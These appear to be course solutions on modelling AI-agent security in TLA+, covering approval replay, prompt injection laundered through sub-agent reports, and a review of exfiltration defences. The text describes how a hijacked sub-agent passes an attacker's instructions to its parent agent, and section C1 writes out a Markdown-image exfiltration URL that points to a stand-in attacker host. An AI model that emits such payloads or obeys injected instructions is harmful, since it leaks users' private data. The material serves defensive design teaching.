# Module 12 — solutions

## A. Single-use approvals

1. The model proposes `refund(ann)`; a human approves; it runs. The model
   proposes `refund(ann)` again; the harness finds it in `approved` and
   runs it with no review. One approval, two refunds. This is a **replay**.
2. [`SingleUse.tla`](SingleUse.tla) — executing consumes the approval:

   ```tla
   /\ approved' = approved \ {pending}
   ```

3. A second identical refund needs a second approval. That is right: the
   human who approved one refund was not asked about two. If the workflow
   needs two, the *call* should say so (an amount, or a count) so that what
   is reviewed is what happens.
4. Add `Expire(c) == c \in approved /\ approved' = approved \ {c} /\ ...`,
   enabled at any time — module 07's treatment of timeouts. No clock: "may
   expire at any moment" covers every expiry setting. `OneRunPerApproval`
   still holds, and you would add a witness that an approved call *can*
   still run, to be sure expiry has not made approval useless.

## B. Sub-agent laundering

1. The sub-agent fetches a page and is hijacked (and correctly marked
   tainted). Its report enters the parent's context carrying the attacker's
   instructions: the parent is now hijacked, but its `tainted` flag is
   still FALSE, because the harness treats a sub-agent's report as trusted
   text. The parent reads private data and sends it out; the guardrail
   never fires. `TaintIsSound` fails at state 3 (`SubAgentReports`), two
   steps before the leak.
2. [`SubAgent.tla`](SubAgent.tla):

   ```tla
   SubAgentReports ==
       /\ hijacked' = (hijacked \/ subHijacked)
       /\ tainted' = (tainted \/ subTainted)          \* propagate the label
       /\ ...
   ```

3. Two designs:
   - **Constrain the report's shape.** The sub-agent returns a value from a
     fixed, small vocabulary — a boolean, an enum, a number, a record
     validated against a strict schema with no free-text fields. Free text
     can carry instructions; `{"in_stock": true, "price": 12.5}` cannot
     (given a parser that rejects anything else). The harness must enforce
     the schema, *not* ask a model whether the report "looks safe". In the
     spec: `SubAgentReports` leaves `hijacked` unchanged, justified by the
     schema.
   - **Keep the parent tainted but take away what makes taint dangerous.**
     Split the parent: one agent with private data and no exposure to the
     report; another that reads the report and has no private data and no
     outbound channel beyond a constrained result. This is the
     plan-then-execute or "dual agent" pattern (see C4).

   Either way the benefit is preserved by *removing a capability*, not by
   trusting content.

## C. Design review

1. Intends to remove leg 3 (outbound) but does not: a Markdown image whose
   URL contains the data — `![x](https://evil.example/?q=SECRET)` — is an
   outbound channel as soon as a client renders it. Outbound channels must
   be enumerated by effect, not by tool name.
2. Narrows leg 3, but a ticketing system that outsiders can *read* (their
   own tickets, or public ones) is an exfiltration path, and one outsiders
   can *write* to is also a source of untrusted content. An allowlisted
   destination is only safe if the attacker cannot observe it.
3. Removes nothing. The checker is an LLM reading attacker-influenced text,
   so it is itself injectable, and "contains private data" is not a
   decidable property of an encoded or paraphrased message. It lowers the
   probability; in this course's terms it is an assumption, not a guard.
4. Sound in principle: the phase with private data never sees untrusted
   content, and the phase that sees untrusted content cannot choose
   actions. The obligations: the list really is fixed (arguments too, not
   only tool names), and results of untrusted reads cannot flow into the
   arguments of later calls on the list.

## D. The "approve" policy (sketch)

Add phases for "awaiting human" and a pending send; `HumanApproves`,
`HumanDenies`. With an unconstrained human, `NoLeak` fails: the human may
approve the exfiltrating send. What you *can* prove without assumptions:

```tla
NoUnreviewedLeak == leaked => humanApprovedASend
```

"Any leak was approved by a person." To prove `NoLeak` itself you must
assume the human never approves a leaking send — and stating it that
baldly is the value of the exercise. A reviewer shown an opaque blob, or
the hundredth prompt of the day, does not satisfy that assumption. Human
approval moves responsibility; it only adds safety if the human can
actually evaluate what they are shown.
